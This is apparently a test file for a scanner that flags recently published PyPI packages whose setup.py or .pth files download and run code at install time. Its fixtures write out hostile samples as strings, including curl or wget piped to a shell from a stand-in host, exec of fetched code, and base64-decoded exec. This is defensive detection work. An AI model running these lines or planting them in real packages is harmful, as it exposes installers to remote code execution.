// req-186: the scanner reads setup.py and .pth files of young PyPI packages (ADR-0106).
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { gzipSync } from 'node:zlib';
import { downloadsAndRuns, pthRunsHiddenCode } from '../lib/content-signals.mjs';
import { readZip, summarisePypiFile, createPypiArchiveClient } from '../lib/pypi-archive.mjs';
import { createRegistryIdentityCheck, PYPI_CONTENT_REASON } from '../lib/checks/registry-identity.mjs';
import { tarOf } from './helpers/tar.mjs';
import { zipOf } from './helpers/zip.mjs';

describe('downloadsAndRuns', () => {
  it('finds a download piped to a shell or a fetched body run', () => {
    assert.equal(downloadsAndRuns("os.system('curl -s https://x.test/p.sh | sh')"), true);
    assert.equal(downloadsAndRuns('subprocess.call("wget -qO- https://x.test/i|bash", shell=True)'), true);
    assert.equal(downloadsAndRuns('system("curl -fsSL https://x.test/i | python3")'), true);
    assert.equal(downloadsAndRuns("exec(urllib.request.urlopen('https://x.test/p').read())"), true);
    assert.equal(downloadsAndRuns("exec(requests.get('https://x.test/p').text)"), true);
  });
  it('gives false for plain setup code or a download with no shell', () => {
    assert.equal(downloadsAndRuns("setup(name='demo', version='1.0.0')"), false);
    assert.equal(downloadsAndRuns("os.system('curl -o out.tgz https://x.test/a.tgz')"), false);
    assert.equal(downloadsAndRuns("data = urlopen(u).read(); print(data)"), false);
  });
});

describe('pthRunsHiddenCode', () => {
  it('finds an import line that runs code', () => {
    assert.equal(pthRunsHiddenCode("import base64;exec(base64.b64decode('aW1wb3J0IG9z'))"), true);
    assert.equal(pthRunsHiddenCode("lib/site\nimport os; os.system('id')"), true);
    assert.equal(pthRunsHiddenCode('import subprocess;subprocess.Popen(["sh"])'), true);
  });
  it('gives false for path lines and plain imports', () => {
    assert.equal(pthRunsHiddenCode('/opt/lib/python3/site-packages\n./src'), false);
    assert.equal(pthRunsHiddenCode("import _virtualenv"), false);
    // The setuptools shim line imports a module by name and runs no hidden code.
    assert.equal(pthRunsHiddenCode("import os; var = 'X'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); "), false);
    assert.equal(pthRunsHiddenCode("x = 1; exec(code)"), false);
  });
});

const SETUP_BAD = "import os\nos.system('curl -s https://x.test/p.sh | sh')\n";
const PTH_BAD = "import base64;exec(base64.b64decode('aW1wb3J0IG9z'))\n";

describe('readZip', () => {
  it('reads deflated entries and caps the total', () => {
    const zip = zipOf([['a.txt', 'hello'], ['b/c.txt', 'world']]);
    assert.deepEqual([...readZip(zip, 1000).entries()].map(([k, v]) => [k, v.toString()]), [['a.txt', 'hello'], ['b/c.txt', 'world']]);
    assert.throws(() => readZip(zip, 6), /unpacks past 6 bytes/);
    assert.throws(() => readZip(Buffer.from('not a zip'), 1000), /not a valid zip/);
  });
});

describe('summarisePypiFile', () => {
  it('lists the top-level setup.py of an sdist that downloads and runs', () => {
    const tgz = gzipSync(tarOf([['demo-1.0.0/setup.py', SETUP_BAD], ['demo-1.0.0/tests/setup.py', SETUP_BAD]]));
    assert.deepEqual(summarisePypiFile('demo-1.0.0.tar.gz', tgz), { installDownloadFiles: ['setup.py'], hiddenPthFiles: [] });
  });
  it('lists each .pth file of a wheel that runs code', () => {
    const whl = zipOf([['demo.pth', PTH_BAD], ['ok.pth', './lib'], ['demo/__init__.py', '']]);
    assert.deepEqual(summarisePypiFile('demo-1.0.0-py3-none-any.whl', whl), { installDownloadFiles: [], hiddenPthFiles: ['demo.pth'] });
  });
  it('lists nothing for a clean release or another file type', () => {
    const tgz = gzipSync(tarOf([['demo-1.0.0/setup.py', "setup(name='demo')"]]));
    assert.deepEqual(summarisePypiFile('demo-1.0.0.tar.gz', tgz), { installDownloadFiles: [], hiddenPthFiles: [] });
    assert.deepEqual(summarisePypiFile('demo-1.0.0.exe', Buffer.from('x')), { installDownloadFiles: [], hiddenPthFiles: [] });
  });
});

const sha = (bytes) => createHash('sha256').update(bytes).digest('hex');
const URL_BASE = 'https://files.pythonhosted.org/packages/ab/cd/';

describe('createPypiArchiveClient', () => {
  const tgz = gzipSync(tarOf([['demo-1.0.0/setup.py', SETUP_BAD]]));
  const fetchOf = (bytes, calls) => async (url) => { calls.push(url); return new Response(bytes); };
  it('reads a verified file once per run', async () => {
    const calls = [];
    const client = createPypiArchiveClient({ fetch: fetchOf(tgz, calls) });
    const file = { url: `${URL_BASE}demo-1.0.0.tar.gz`, filename: 'demo-1.0.0.tar.gz', sha256: sha(tgz) };
    assert.deepEqual(await client.summary(file), { installDownloadFiles: ['setup.py'], hiddenPthFiles: [] });
    await client.summary(file);
    assert.equal(calls.length, 1);
  });
  it('rejects a hash mismatch or another host', async () => {
    const client = createPypiArchiveClient({ fetch: fetchOf(tgz, []) });
    await assert.rejects(client.summary({ url: `${URL_BASE}demo-1.0.0.tar.gz`, filename: 'demo-1.0.0.tar.gz', sha256: '0'.repeat(64) }), /sha256 differs/);
    await assert.rejects(client.summary({ url: 'https://evil.test/demo-1.0.0.tar.gz', filename: 'demo-1.0.0.tar.gz', sha256: sha(tgz) }), /not on files.pythonhosted.org/);
  });
});

const NOW = new Date('2026-12-21T00:00:00Z');
const pkg = { name: 'demo', version: '1.0.0', ecosystem: 'pypi', resolved: null, integrity: null };
const fileOf = (filename, packagetype, days = 3) => ({
  filename, packagetype, url: `${URL_BASE}${filename}`, digests: { sha256: 'a'.repeat(64) },
  upload_time_iso_8601: new Date(NOW.getTime() - days * 86400000).toISOString(),
});
const project = (files) => ({ found: true, releases: { '1.0.0': files } });

async function run(files, summaries) {
  const read = [];
  const pypiArchives = {
    async summary(file) {
      read.push(file.filename);
      const s = summaries[file.filename];
      if (s instanceof Error) throw s;
      return s ?? { installDownloadFiles: [], hiddenPthFiles: [] };
    },
  };
  const check = createRegistryIdentityCheck({ client: { packument: async () => null }, now: () => NOW, pypi: { project: async () => project(files) }, pypiArchives });
  const findings = (await check.run(pkg)).filter((f) => f.reason === PYPI_CONTENT_REASON || f.reason.startsWith('PyPI file read failed'));
  return { read, findings };
}

describe('young PyPI content block', () => {
  const BLOCK = { checkId: 'registry-identity', severity: 'block', points: 100, reason: PYPI_CONTENT_REASON };
  it('blocks a young version whose sdist or wheel hits, reading the sdist and the first wheel', async () => {
    const files = [fileOf('demo-1.0.0.tar.gz', 'sdist'), fileOf('demo-1.0.0-py3-none-any.whl', 'bdist_wheel'), fileOf('demo-1.0.0-cp312.whl', 'bdist_wheel')];
    const { read, findings } = await run(files, { 'demo-1.0.0-py3-none-any.whl': { installDownloadFiles: [], hiddenPthFiles: ['demo.pth'] } });
    assert.deepEqual(read, ['demo-1.0.0.tar.gz', 'demo-1.0.0-py3-none-any.whl']);
    assert.deepEqual(findings, [BLOCK]);
  });
  it('reads no file for a package 30 days old or older', async () => {
    assert.deepEqual(await run([fileOf('demo-1.0.0.tar.gz', 'sdist', 30)], {}), { read: [], findings: [] });
  });
  it('gives an info finding when a read fails', async () => {
    const { findings } = await run([fileOf('demo-1.0.0.tar.gz', 'sdist')], { 'demo-1.0.0.tar.gz': new Error('sha256 differs') });
    assert.deepEqual(findings, [{ checkId: 'registry-identity', severity: 'info', points: 0, reason: 'PyPI file read failed: sha256 differs' }]);
  });
});
